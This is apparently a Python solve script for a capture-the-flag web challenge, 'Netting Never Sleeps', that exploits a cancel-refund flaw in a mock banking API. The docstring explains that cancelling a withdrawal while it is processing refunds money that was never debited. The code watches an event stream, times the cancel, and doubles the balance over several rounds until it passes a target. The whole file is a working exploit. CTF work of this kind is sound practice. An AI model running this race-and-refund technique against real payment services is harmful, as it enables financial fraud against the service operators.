"""Netting Never Sleeps (LISAthon ADAPT 2026, web/fin 235) solve.

Bug: the balance is debited only when the worker settles, but POST /cancel/{id}
during `processing` refunds the amount anyway, and the worker then skips the
settle (settle_skipped). So a cancel credits money that was never taken.
One cancel is enough (probe1: 400 -> 500); the 2nd cancel always got 409.
Each round withdraws the whole balance and cancels it -> balance doubles.
600 -> 76800 in 7 rounds.

usage: py -3.13 solve.py   (uses session.txt; creates one if missing)
"""
import json, os, threading, time, urllib.request, uuid

H = "https://netting.ctf.schlisa.org"
if not os.path.exists("session.txt"):
    open("session.txt", "w").write(str(uuid.uuid4()))
SID = open("session.txt").read().strip()
TARGET = 50000.0
N_CANCEL = 1


def req(method, path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(H + path, data=data, method=method,
                               headers={"X-Session": SID, "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def log(*a):
    print(f"{time.time():.3f}", *a, flush=True)


bank_started = {}
lock = threading.Lock()


def started(wid):
    with lock:
        return bank_started.setdefault(wid, threading.Event())


def sse():
    r = urllib.request.Request(f"{H}/events?session={SID}", headers={"X-Session": SID})
    with urllib.request.urlopen(r, timeout=600) as resp:
        for line in resp:
            line = line.decode().strip()
            if line.startswith("data:"):
                ev = json.loads(line[5:])
                log("SSE", ev)
                if ev["event"] == "bank_call_started":
                    started(ev["id"]).set()


def balance():
    return json.loads(req("GET", "/balance")[1])["balance"]


def one_round(amount):
    st, body = req("POST", "/withdraw", {"amount": amount})
    log("withdraw", st, body)
    wid = json.loads(body)["id"]
    if not started(wid).wait(20):
        raise SystemExit("no bank_call_started event")
    barrier = threading.Barrier(N_CANCEL)
    res = []

    def c():
        barrier.wait()
        res.append(req("POST", f"/cancel/{wid}"))
    ts = [threading.Thread(target=c) for _ in range(N_CANCEL)]
    [t.start() for t in ts]; [t.join() for t in ts]
    for r in res:
        log("cancel", r)
    time.sleep(1.5)  # let the worker finish (settle_skipped) before the next round


def main():
    threading.Thread(target=sse, daemon=True).start()
    time.sleep(1)
    for rnd in range(12):
        b = balance()
        log(f"round {rnd} balance", b)
        if b >= TARGET:
            break
        one_round(b)
        time.sleep(1)
    st, body = req("GET", "/report")
    log("report", st)
    print(body)
    open("report_response.txt", "w", encoding="utf-8").write(body)


main()
